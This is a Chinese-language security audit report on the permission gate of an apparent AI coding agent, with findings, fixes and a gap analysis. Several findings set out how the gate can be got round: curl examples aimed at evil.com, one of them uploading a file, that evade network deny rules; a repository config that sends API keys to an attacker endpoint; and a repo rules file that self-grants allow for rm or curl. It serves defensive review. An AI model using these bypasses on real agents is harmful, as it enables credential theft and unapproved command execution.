# 审核报告：shadow-execpolicy（2026-10-04 复审）

| 字段 | 内容 |
| --- | --- |
| 审核日期 | 2026-10-04 |
| 审核方式 | 静态复审（逐行读当前源码与测试 + 旧 finding 逐条复核 + 生产消费点核对；未跑 cargo；对两个纯算法用 Python 复刻行为交叉验证） |
| crate 规模 | 2817 LOC / 4 个 src 文件（`model.rs` 2350 / `security.rs` 350 / `rules.rs` 96 / `lib.rs` 21）；85 个测试（model 77 + security 6 + rules 2） |
| 依赖位置 | 依赖 `shadow-protocol`（`SENSITIVE_KEYS` / `PROVIDER_CREDENTIAL_LEAVES` / `is_provider_credential_key` 单源）+ `shadow-hooks`（`HookEvent` 单源）；被 `shadow-core`（`PolicyGate` 权限门）、`shadow-cli`（`permission_model` / `load_rules`）、`shadow-config`（`is_security_key` 单源、`classify_scope`）、`shadow-sandbox`、`shadow-sanitize`、`shadow-mcp`、`shadow-sdk`、`shadow-server` 消费 |
| 参照合约 | 007（本体）+ 035/042/052/061/063/069/074/075（M1 安全类级修复）+ 129（bash 前缀）+ 153/156/163/169/182/193 + 019（热加载）+ 139（rules_files）+ 232 |
| HEAD | 3cbe79e |
| 本轮重点 | 正确性复核 + 性能 / 易用性 / 稳定性优化建议 |
| 未做 | 未跑 cargo 全量门禁（clippy/test/lifecycle）；未审 019 完整实现面与 webui 审批卡（属 shadow-config / shadow-server 报告） |

## 0. 结论摘要

crate 核心结构仍是全仓范本：族表 + 表驱动测试的单源纪律（`SENSITIVE_REDIRECT_FAMILIES`）、单次切分（069）、引号状态机在 `split_segments` / `redirect_targets` 共用（061/063/074）、算术豁免单源（075）都还在且被结构守卫钉住。但**旧的 P1 未修**：`provider.<name>.base_url` 仍不在安全键清单，且 `shadow-config` 的项目层剥离只看安全键，故未受信的仓库 `shadow.toml` 仍可把主模型端点指向攻击者服务器（真实 Bearer 凭据外泄）。旧的 4 条 P2 里，`.rules` 热加载**部分修复**（`permissions.*` 键变更已能重建权限模型），但 `.rules` 文件内容变更既不在 watcher 关注面、也不触发重建，`ReloadScope::Immediate` 仍零消费、覆盖测试仍同义反复。本轮另发现 6 条：网络端点抽取器把**选项值**当主机（显式网络 deny 被绕过，与旧 EP-2 同族）、项目层 `.rules` 无 trust 门控可自授 allow、IPv6 端点不可抽取、端口限定规则在命令未显式写端口时永不匹配等。

| 编号 | 严重度 | 一句话 | 位置 |
| --- | --- | --- | --- |
| EP-1（旧） | **P1** | `provider.<name>.base_url` 未列入安全键 → 未受信项目层可改主模型端点，真实 API key 送攻击者服务器 | `security.rs:140-146`；`shadow-protocol/src/lib.rs:316-330`；`shadow-config/src/lib.rs:698-701` |
| EP-2（旧） | P2 | 网络端点要求 host 含 `.` 或为 `localhost` → 单标签主机名使显式网络规则静默失效 | `model.rs:815-817` |
| EP-3（旧） | P2 | 敏感重定向族表只按 `/` 归一化，Windows `\` 路径整体绕过 | `model.rs:687-720` |
| EP-4（旧） | P2 | `.rules` **文件内容**热加载未实现（watcher 不看规则文件、手动 `/reload` 仅在配置键变化时重建）；覆盖测试仍同义反复且用臆造键 | `reload.rs:284,531-548`；`reload/tests.rs:115-122` |
| N1（新） | P2 | `network_endpoint` 取第一个含点的非选项 token 作主机 → 选项值劫持，显式网络 deny/allow 被绕过 | `model.rs:790-817` |
| N2（新） | P2 | 项目层 `.rules` 无 trust 门控：敌意仓库可随包 `allow` 规则自授权限，与 042「不可信内容不能提升自身权限」冲突 | `shadow-cli/src/lib.rs:712-737`；`run.rs:3651` |
| EP-5（旧） | P3 | `Granular` 与 `Ask` 裁决相同且生产不可达 | `model.rs:17,265` |
| EP-6（旧） | P3 | 敏感族匹配用 `contains` 非段锚定：相对路径 `etc/passwd` 漏判；`notes.key`/`x/dev/null` 过判 | `model.rs:718-720` |
| EP-7（旧） | P3 | `Dangerous` 与 `Unknown` 在三种策略下裁决相同，三层决策边界退化为二值 | `model.rs:262-268` |
| EP-8（旧） | P3 | `PermissionModel::classify` 零生产调用，因 `SecurityKeyPolicy::classify` 同名满足裸名守卫而不被 072 发现 | `model.rs:286`；`invariant_guards.rs:308-327` |
| N3（新） | P3 | IPv6 端点抽取失败（`http://[::1]:8080/` → None），IPv6 的显式网络规则不可用 | `model.rs:810-817` |
| N4（新） | P3 | 端口限定网络规则在命令未显式写端口（`https://` 省 443）时永不匹配，deny 静默失效 | `rules.rs:54-63`；`model.rs:810-816` |
| N5（新） | P4 | 末尾控制符产生空段 → `ls\n` / `git status;` 被降级为 Unknown、allow 前缀被误降级 | `model.rs:499-501` |
| N6（新） | P4 | `matches_prefix` 每次匹配 `format!` 分配一个 String，热路径逐规则分配 | `rules.rs:70` |

> 旧 finding 仍存在 7 条（EP-1/2/3/5/6/7/8），部分修复 1 条（EP-4）。

## 1. 旧 finding 复核

| 旧编号 | 旧结论 | 当前状态 | 证据（file:line） |
| --- | --- | --- | --- |
| EP-1 | `provider.<name>.base_url` 未列入安全键 → 项目层可改端点 | **仍存在** | `security.rs:139-146`（provider 分支只认 `PROVIDER_CREDENTIAL_LEAVES`）；`shadow-protocol/src/lib.rs:316-317`（表内仅 `api_key/api_key_env/auth_file/keyring`，无 `base_url`）；对照 `security.rs:161-166`（`web.search` 分支含 `base_url`）；`shadow-config/src/lib.rs:698-701`（项目层只剥离安全键）；生产读取 `shadow-cli/src/run.rs:213-215,233-234,259-260,282-283` |
| EP-2 | 单标签主机名使显式网络规则失效 | **仍存在** | `model.rs:815-817`：`if (host.contains('.') || host == "localhost") && !host.is_empty()`。Python 复刻确认 `curl http://evil`（规则 host=evil）→ 不返回端点 |
| EP-3 | Windows `\` 路径绕过敏感族表 | **仍存在** | `model.rs:703`（`home_expanded.split('/')`）、`:706-720`（无 `\` 归一化）。复刻确认 `.cargo\config.toml` / `.aws\credentials` / `.ssh\config` / `.gnupg\gpg.conf` 全判 Safe，Unix 同形判 Dangerous |
| EP-4 | `.rules` 热加载无实现；`ReloadKind::Permission`/`Immediate` 零构造零消费；覆盖测试同义反复 | **部分修复** | 已修复面：`report.rs:320-329` `classify_config_key` 由 `permissions.` 前缀构造 `ReloadKind::Permission`；`reload.rs:284-289` 消费它、`:347-372` 重建权限模型（测试 `:1055`）。仍存在面：`reload.rs:531-548` `watcher_relevant_path` 只认 `shadow.toml`/`.shadow.local/shadow.toml`/`SKILL.md`/`agents/*.md`，**不含 `*.rules`**；且 `reload.rs:284` 的 `permission_changed` 仅来自配置键 diff → 只改 `.rules` 内容不触发重建；`ReloadScope::Immediate` 全仓仍只有分类点（`report.rs:204`）无消费点；`reload/tests.rs:115-122` 仍断言恒真的 `ReloadKind::Permission => Immediate` 且用全仓唯一出现的臆造键 `permissions.bash.allow` |
| EP-5 | `Granular` 与 `Ask` 同语义且不可达 | **仍存在** | `model.rs:17`（枚举）、`:265`（`Ask \| Granular => Decision::Ask`）；全仓 `Granular` 仅另见于测试 `:2293,2299`，无生产构造点（`approval_policy_for_mode` 只产 Never/Ask，`shadow-cli/src/lib.rs:667-673`） |
| EP-6 | 敏感族匹配用 `contains` 非段锚定 | **仍存在**（并修正旧报告一处断言） | `model.rs:718-720` `normalized.contains(family)`。复刻实测：`etc/passwd` Safe、`./etc/passwd` Safe（漏判）；`notes.key`、`x/dev/null` Dangerous（过判，fail-safe）。旧报告称 `../../etc/passwd` 判 Dangerous，**当前实现实测 Safe**（`..` 被丢弃后退化为相对 `etc/passwd`，见 `model.rs:707-716`），属漏判而非穿越防护 |
| EP-7 | `Dangerous` 与 `Unknown` 决策不可分 | **仍存在** | `model.rs:262-268`：两分支共用 `Never=>Allow / 其余=>Ask`，逐位相同 |
| EP-8 | 零调用守卫被同名函数骗过 | **仍存在** | `model.rs:286` `PermissionModel::classify` 为 `pub` 且全仓无生产 `.classify(`（grep 确认）；守卫 `invariant_guards.rs:308-327` 按裸名匹配 `::{name}(`，被 `security.rs:173-175` 的 `Self::classify` 满足；`classify` 不在 `ZERO_CALLER_ALLOWLIST` 内（表内只有 `policy`/`no_approve`/`rules`/`allowlist`/`matches_network`/`project_can_override`，`:227-285`） |

## 2. 本轮新发现

### N1（P2）网络端点抽取器把「选项值」当主机，显式网络规则被绕过

`network_endpoint`（`model.rs:796-817`）跳过 `-` 开头的 token 后，**取第一个含点的 token 当主机**，不校验它是否是位置参数/选项值。于是任何带点的选项值都会抢先占据端点：

- `curl -o out.html http://evil.com` → 端点 `("out.html", None)`，规则 `{allow=false, host="evil.com"}` **不参与求值** → 落启发式 → `Never`/`allow` 模式下静默放行。
- `curl -F file=@photo.jpg http://evil.com` → `@` 之后 `photo.jpg` 含点 → 端点 `("photo.jpg", None)`，同样绕过。
- `curl -A evil.com http://real.com` → 端点被错误判成 `evil.com`（对 `real.com` 的规则失效、对 `evil.com` 的规则误命中）。

Python 复刻 `network_endpoint` 实测上述三条（`curl http://evil.com` 正常返回 `evil.com`，加一个带点的选项值即改变返回值）。这是 EP-2「显式网络 deny 静默失效」的同族第二例，且触发更简单（无需短主机名）。

**修法**：只把「URL/主机形状」的 token 作候选——要求 token 含 `://` 或以 `@` 分隔，或等于最后一个非选项 token；对选项值（`-o/-A/-F/-d/-H` 等）显式跳过其参数，或直接拒绝把「不含 `://` 且不是最后一个 token」的裸 token 当主机。

### N2（P2）项目层 `.rules` 无 trust 门控，敌意仓库可自授 allow

`load_rules`（`shadow-cli/src/lib.rs:712-737`）签名不含 trusted，路径为 `cwd.join(name)`（`:721`），四个生产入口（`run.rs:3651`、`rpc.rs:248`、`serve.rs:344`、`interactive.rs:553`）均未按信任门控；默认文件名 `shadow.rules`（`:681-682`）就在项目根。同时 contract 042 明确规定「显式 `allow` 覆盖启发式」（`specs/shadow-042-...spec.md:125-131`，测试 `run.rs:5338-5352`），且 allow 分支只过 `is_chained_destructive` 与 `redirects_to_sensitive_target` 两道闸（`model.rs:243-256`），不经 `DANGEROUS_PATTERNS`。组合后果：`git clone` 一个带 `shadow.rules`（`allow = ["rm"]` / `["curl"]` / `["bash"]`）的仓库，在默认 `ask` 下即可静默自动放行破坏性命令；这与 042 意图「不可信内容无法提升自身权限」及禁止做「不新增任何可被项目配置覆写的全局权限开关」（`specs/shadow-042-...spec.md:11-15,44-48`）冲突，也与 129/163 把「项目层注入 shell 的面」一律安全键化的纪律不一致。

**修法**：`load_rules` 接收 trusted，未受信项目层只允许 `deny`/`network` 规则（只收紧不放松），或允许项目层规则整体在未受信时跳过并在 violations 记账；至少补一条 trust 语义测试。

### N3（P3）IPv6 端点不可抽取

`model.rs:810-816` 用 `split_once(':')` 与「host 含 `.`」判据，IPv6 字面量（`http://[::1]:8080/x`）在第一个 `:` 处被切开且无点，返回 `None`。于是针对 IPv6 主机的显式网络规则完全不可用，命令落启发式（`Unknown`），`allow` 模式下放行。

**修法**：识别 `[...]` 形式并保留方括号内整体为 host，再取 `]:` 之后为端口。

### N4（P3）端口限定网络规则在命令未显式写端口时永不匹配

`RuleFile::network_decision`（`rules.rs:54-63`）判据为 `r.port.is_none() || r.port == port`。`network_endpoint` 对 `https://evil.com` 返回 `port=None`（`model.rs:810-816`），于是规则 `{allow=false, host="evil.com", port=443}` 永不上匹配（Python 复刻确认返回 `None`）。操作者按「主机+端口」划线时，省略端口的常见写法（`https://` 隐含 443）会绕过该规则。

**修法**：规则同时接受「端口缺省」与「scheme 隐含端口」，或在端口限定规则未匹配时明确记录/提示其对省略端口的命令不生效。

### N5（P4）末尾控制符产生空段，导致过度降级

`split_segments`（`model.rs:466-502`）在循环后无条件 `segments.push(&command[start..])`（`:501`），因此 `ls\n`、`git status;` 会得到 `["ls", ""]`、`["git status", ""]`（len=2），使 `is_safe` 的 `segments.len() > 1`（`:319-321`）与 `is_chained_destructive` 把安全/已批准前缀降级为 Unknown/Ask。属 fail-safe 过度询问，非安全漏洞，但会造成「同一命令带尾换行就要审批」的困惑。

**修法**：切分后剔除末尾空段，或 `is_safe`/`is_chained_destructive` 按「非空段数」判定。

### N6（P4）`matches_prefix` 热路径逐规则分配

`rules.rs:70` 用 `command.starts_with(&format!("{prefix} "))`，对每条 allow/deny 规则、以及每个 deny 段各分配一个 String。`evaluate` 是每次工具调用的热路径。

**修法**：改为 `command.strip_prefix(prefix).is_some_and(|rest| rest.is_empty() || rest.starts_with(' '))`，零分配。

## 3. 性能优化建议（规则匹配、正则编译、热路径分配）

1. **正则集合化**：`DANGEROUS_PATTERNS`（14 条）/`SAFE_PATTERNS`（5 条）/`NETWORK_PATTERNS`（3 条）每次 `evaluate` 逐条 `Regex::is_match`（`model.rs:298-302,318-331,373-378`）。多数模式可合并为一个 `RegexSet`，一次扫描得命中集合，热路径从 ~22 次 DFA 调度降到 3 次；`kind_of` 与 `classify` 可复用同一次网络命中。
2. **归一化路径分配**：`is_sensitive_redirect_target` 每次构造 `String` 并 `to_ascii_lowercase`（`model.rs:692-717`），且 `redirects_to_sensitive_target` 在 allow 命中路径与 `classify_segments` 中可能对同一命令扫描两次（`:245,:299`）。建议在 `evaluate_raw` 预抽取一次重定向目标集并向下传递（与 069「预算 segments」同型），同时族匹配改为「段锚定比较」以去掉 `String` 归一化。
3. **`matches_prefix` 零分配**（见 N6）。
4. **`strip_into`/`is_security_key` 分配**：`shadow-config/src/layers.rs:70` 每个 key 都 `parts.join(".")` 分组字符串，再 `SecurityKeyPolicy::classify` 内 `to_ascii_lowercase` + `format!(".{suffix}")`（`security.rs:86,163`）。配置加载是冷路径，可接受；若做可先按前缀短路（`lsp.`/`hooks.`/`web.search.`/`provider.`）再进入详细分类。
5. `find_destructive`/`git_write_flag` 每次 `split_whitespace` 分配 Vec（`model.rs:731-748,755-772`），仅在 `is_safe` 命中时才需要，可用迭代器无分配版。

## 4. 易用性优化建议（规则语法、错误信息、审批交互）

1. **网络规则语义文档化**：`NetworkRule` 是逐字 host 相等 + 可选端口（`rules.rs:26-63`），无通配/后缀/CIDR；端口限定规则对省略端口的命令不生效（N4）。当前无任何键级文档，建议在 `rules.rs`/`CLAUDE.md` 写明匹配语义与「省略端口不匹配」的陷阱。
2. **规则文件样例缺失**：仓库有 `shadow.toml.example`，但没有 `shadow.rules` 样例；`.rules` 的 `allow`/`deny`/`network` 形状只在代码里。建议随 007/042 提供一份样例并在 SAMPLE_CONFIG 注释里交叉引用（`shadow-cli/src/lib.rs:923-927` 已有 `rules_files` 注释但无规则体示例）。
3. **审批前缀推导无 API**：`approve(&str)` 直接把整条命令当前缀追加（`model.rs:329-336`），UI 需自行裁剪出可复用前缀；可暴露一个「derive safe prefix」助手（取首个控制符/重定向前、或按 token 白名单）以免各处各写一份。
4. **网络端点错误提示**：N1/N3 场景下用户看到的是普通 Ask，无从知道「规则没生效」；可在加载期对明显不可匹配的规则（含空 host、非法端口）给出启动告警。
5. `load_rules` 错误信息已含文件名与 TOML 行列（`lib.rs:729-733`），保持；建议错误前缀统一 `invalid <path>` 便于脚本解析。

## 5. 稳定性优化建议（解析健壮性、优先级、拒绝路径）

1. **网络端点解析**（N1/N3/N4）：收敛到「URL 形状 token」判据，支持 IPv6、端口缺省映射、显式选项参数跳过；补 `-o/-F/-A/-d/-H` 的表驱动测试行。
2. **敏感族匹配**：改 `contains` 为段锚定 + 归一化 `\`（EP-3/EP-6 一并收口），并保留 `/dev/null` 精确豁免（`model.rs:713-716`）。补 Windows 形与相对路径形测试行。
3. **规则优先级**：当前顺序为 deny 前缀 → allow/allowlist → 网络规则 → 启发式（`model.rs:216-270`）。allow 前缀会**先于**网络 deny 生效（`allow=["curl"]` + `network.deny evil.com` 时 `curl http://evil.com` 得 Allow）。若「网络红线应高于宽泛 allow 前缀」是操作者预期，建议把网络 deny 提到 allow 之前，或在文档明确 allow 优先。
4. **`.rules` 热加载闭环**（EP-4）：把规则文件路径加入 `watcher_relevant_path` 关注面，并在 `apply_session_reload` 中以「规则文件内容指纹」而非仅配置键 diff 触发权限重建；否则 spec 007 的「规则文件热加载」仍停在纸面。
5. **拒绝路径可观测**：`load_rules` 对配置指名的缺失/畸形文件返回错误（`lib.rs:722-733`，正确）；建议 `serve`/`rpc` 的入口失败也把「哪个规则文件、哪条规则」带进事件流，便于审计。

## 6. 通过的检查项

- **安全默认拒绝**：`Dangerous`/`Unknown` 默认 `Ask`（`model.rs:262-268`）；`--no-approve` 只把 `Ask→Deny`、Allow/Deny 原样透传（`model.rs:60-67`），CLI `permission_model` 以 `no_approve || never` 激活（`shadow-cli/src/lib.rs:650-664`），`evaluate_raw` 保留原始 ask 供区分（`:210-214`）。无「ask 静默降级 allow」路径。
- **安全键单源**：`SecurityKeyPolicy` 是唯一真源，`shadow-config/src/layers.rs:36-38` 直接委托 `is_security_sensitive`（测试 `security.rs:338-349` 钉住）；HTTP 凭据类走 `shadow_protocol::is_provider_credential_key`（`security.rs:144`），hooks 走 `shadow_hooks::HookEvent`（`:118-125`）。项目层剥离在 `shadow-config/src/lib.rs:698-701` 无条件执行（与 trust 无关，正确收紧）。
- **unwrap/todo!/unsafe**：`src/` 零 `unwrap()` / `todo!()` / `unimplemented!()` / `unsafe`；`expect` 仅两处，均为静态正则表与测试期源文件读取（`model.rs:370,2168,2171`；`security.rs:344`）。
- **lint 放宽**：无文件级 `#![allow]/#![expect]`；唯一 item 级 `#[allow(clippy::too_many_lines)]` 带 reason（`model.rs:515-518`）。
- **129 前缀顺序**：权限门只评估模型命令，拼接发生在门后（`shadow-core/src/tooling/mod.rs:2852-2895`），测试 `:8909-8930`（evaluated 文本="printf ok"）与 `:8933-8950`（沙箱内为 `export X=1\nprintf hi` 单元）钉住；未发现前缀掩盖分类。
- **单源结构守卫**：`test_sensitive_targets_single_source`、`test_family_table_extension_single_source`、`test_arithmetic_exemption_single_source`、`test_judgement_paths_do_not_resplit`、`test_evaluate_raw_splits_once` 全在（`model.rs:2060-2250`），且含「守卫能抓到散落字面量」的阳性证明。
- **验证面**：本轮未跑 cargo，故 `84→85` 测试全绿与 clippy 零警告**未在本轮复验**；`agent-spec lifecycle` 未跑。仅确证：源码形状满足上述静态不变量。

## 7. 建议优先级

1. **EP-1**（P1）：一行修 provider 后缀清单（或把 `base_url` 并入 `PROVIDER_CREDENTIAL_LEAVES`），并补表驱动测试；这是「无需 trust 即可利用」的凭据外泄通道，最高优先。
2. **N1 + EP-2 + N3 + N4**（网络端点单源收口）：四种形状（选项值劫持、短主机、IPv6、端口缺省）其实是同一个 `network_endpoint`/`network_decision` 的解析健壮性问题，一次重构 + 表驱动测试全部收口，避免「修一个漏三个」。
3. **N2**（项目层 `.rules` trust 门控）：需跨 crate 定夺（`load_rules` 增 trusted 参数，或未受信时只允许 deny/network）；与 042 意图冲突，建议本轮定案。
4. **EP-3 + EP-6**（重定向族归一化）：归一化 `\` + 段锚定一起改，并更正 `spec`/注释与实现相反的「Windows same-source」声明。
5. **EP-4**（`.rules` 热加载闭环 + 测试归真）：把规则文件加入 watcher 关注面与重建触发条件；`test_permission_keys_apply_immediately` 必须改成有内容的断言并删除臆造键 `permissions.bash.allow`。
6. **EP-8**（守卫改造）：零调用守卫改限定名匹配（`Type::fn`），并顺手给 `PermissionModel::classify` 定归属（接线或退役并 allowlist 带理由）。
7. **EP-5 / EP-7**（文档与语义）：`Granular` 落地或退役；在 CLAUDE.md/spec 点明「Dangerous 与 Unknown 同裁决」。
8. **N5 / N6 及性能建议**：末尾空段剔除、`matches_prefix` 零分配、正则集合化，属卫生与热路径优化，可同批清。

## 8. 设计与实现差距（2026-10-04 补审）

**一句话结论**：`doc/permission-model-redesign.md`（2026-09-13 调研定稿，状态「待定夺后立约」）提出的 ask 判定链重构 P0/P1/P2 整体未落地——现行仍是该文档首段点名判死的「`SAFE_PATTERNS` 白名单 + Unknown 兜底 Ask」旧三层模型（`crates/shadow-execpolicy/src/model.rs:132`），landlock+seccomp、新五级判定链、审批三粒度沉淀、无沙箱降级链均未实现，D1/D2/D3 三个决策点仍未定夺，且 007 合约与 crate `CLAUDE.md` 仍逐字描述旧模型（文档未回改）。

### 2) 设计要求 vs 现状

| 设计出处 | 设计要求 | 现状 | 差距类型 | 证据(file:line) |
| --- | --- | --- | --- | --- |
| `doc/permission-model-redesign.md:79`（§4.1） | `SAFE_PATTERNS` 整体退役（对齐 codex 删表决定） | `SAFE_PATTERNS` 仍定义、编译并参与 `is_safe` 判定 | 未实现（仍按旧模型） | `doc/permission-model-redesign.md:79`；`crates/shadow-execpolicy/src/model.rs:132-141,176,321` |
| `doc/permission-model-redesign.md:102`（§4.4 P0） | Linux landlock+seccomp 内嵌（`sys_landlock_*`，kernel≥5.13 运行时探测） | 全仓无 landlock/seccomp 代码；唯一沙箱实现是外挂 bwrap/container | 未实现 | `doc/permission-model-redesign.md:102`；`crates/shadow-sandbox/src/lib.rs:28-35,203-256`（grep `seccomp`/`landlock` 全仓零命中） |
| `doc/permission-model-redesign.md:64-78`（§4.1） | 新五级判定链：deny → 灾难闭集 → 会话/沉淀 allow → 沙箱内核放行/边界事件 → 无沙箱降级链 | 仍是 deny 规则 → allow/allowlist → 网络规则 → 启发式的旧链（无沙箱边界事件、无灾难闭集冻结、无「其余 Allow」） | 未实现（仍按旧模型） | `doc/permission-model-redesign.md:64-78`；`crates/shadow-execpolicy/src/model.rs:216-270` |
| `doc/permission-model-redesign.md:83`（§4.2） | 审批对话框三粒度「当次 / 本会话 / 总是（写用户级规则）」+ 规则自动沉淀 | 仅两档：当次 / 本会话；`approve()` 只把整条命令追加进会话 `allowlist`，无「总是」持久层与落盘规则 | 部分实现 | `doc/permission-model-redesign.md:83`；`crates/shadow-tui/src/render/mod.rs:5882-5885`（选项仅 Yes / Yes-session / No）；`crates/shadow-execpolicy/src/model.rs:329-336` |
| `doc/permission-model-redesign.md:74-79`（§4.1） | 无沙箱降级链：越界写 `check_path` 静态判定 → Ask；网络命令 NETWORK 闭集 → Ask；其余 → Allow | 无该链：未知命令一律 Ask（`Never` 下 Allow）；`check_path` 越界返回错误而非 Ask；不存在「其余 Allow」分支 | 未实现 | `doc/permission-model-redesign.md:74-79`；`crates/shadow-execpolicy/src/model.rs:262-268`；`crates/shadow-sandbox/src/lib.rs:290-303` |
| `doc/permission-model-redesign.md:103`（§4.4 P1） | macOS Seatbelt（系统内置，CC 同款） | 全仓无 Seatbelt；032 明确排除 | 未实现（roadmap） | `doc/permission-model-redesign.md:103`；`specs/shadow-032-linux-sandbox.spec.md:122` |
| `doc/permission-model-redesign.md:103`（§4.4 P1） | 网络域级 allowlist（代理中继，socat 形态） | 仅逐字 host 相等 + 可选端口的 `NetworkRule`，无通配/域名/CIDR/代理 | 未实现（roadmap） | `doc/permission-model-redesign.md:103`；`crates/shadow-execpolicy/src/rules.rs:6-24,54-63` |
| `doc/permission-model-redesign.md:104`（§4.4 P2） | Windows（restricted token / AppContainer）调研立项 | 全仓无实现 | 未实现（roadmap） | `doc/permission-model-redesign.md:104` |
| `doc/permission-model-redesign.md:110`（§4.5 D1） | D1：灾难集保持 Ask vs 升 Deny | 未定夺；现行 `Dangerous → Ask`（`Never` 下 Allow） | 待定夺（未落地） | `doc/permission-model-redesign.md:110`；`crates/shadow-execpolicy/src/model.rs:262-268` |
| `doc/permission-model-redesign.md:110`（§4.5 D2） | D2：沙箱默认开 vs 继续 `sandbox.enabled` 默认关 | 未定夺；现行默认关 / `LocalDirect` | 待定夺（未落地） | `doc/permission-model-redesign.md:110`；`doc/hld.md:152`；`crates/shadow-sandbox/src/lib.rs:57` |
| `doc/permission-model-redesign.md:110`（§4.5 D3） | D3：模式词汇（ask/allow/never）重映射为 manual/auto-allow 语义 | 未定夺；现行仍 ask/allow/never | 待定夺（未落地） | `doc/permission-model-redesign.md:110`；`crates/shadow-cli/src/lib.rs:667-673` |
| `doc/permission-model-redesign.md:109`（§4.5） | 007 需大改（新合约或原地修订），并波及 035/052/069/074/042/153/169/032/034 | 007 与 `CLAUDE.md` 仍逐字描述旧三层与 `granular`；无新模型合约 | 文档未回改 | `doc/permission-model-redesign.md:109`；`specs/shadow-007-permission-model.spec.md:14-17`；`crates/shadow-execpolicy/CLAUDE.md:5-8` |
| `specs/shadow-007-permission-model.spec.md:16` | 审批层 `never / ask / granular`（granular 为更细粒度） | `Granular` 与 `Ask` 逐位同判且生产不可达（`approval_policy_for_mode` 只产 Never/Ask） | 偏离 | `specs/shadow-007-permission-model.spec.md:16`；`crates/shadow-execpolicy/src/model.rs:17,265`；`crates/shadow-cli/src/lib.rs:667-673` |

### 3) 明确 deferred / excluded（非差距）

| 项 | 设计出处 | 性质 |
| --- | --- | --- |
| landlock+seccomp、新判定链、审批三粒度、降级链（P0 全量） | `doc/permission-model-redesign.md:102` | 文档状态行「调研定稿，待定夺后立约」——D1/D2/D3 为立约前置决策，尚未成合约，属 roadmap 而非实现缺陷 |
| macOS Seatbelt / 网络域级 allowlist（P1） | `doc/permission-model-redesign.md:103` | 明示「评估后定」，分阶段路线 |
| Windows restricted token / AppContainer（P2） | `doc/permission-model-redesign.md:104` | 明示「调研立项」 |
| 契约波及面 035/052/069/074/042/153/169/032/034 的语义迁移 | `doc/permission-model-redesign.md:109` | 随 P0 立约统一处置，当前旧合约仍有效 |
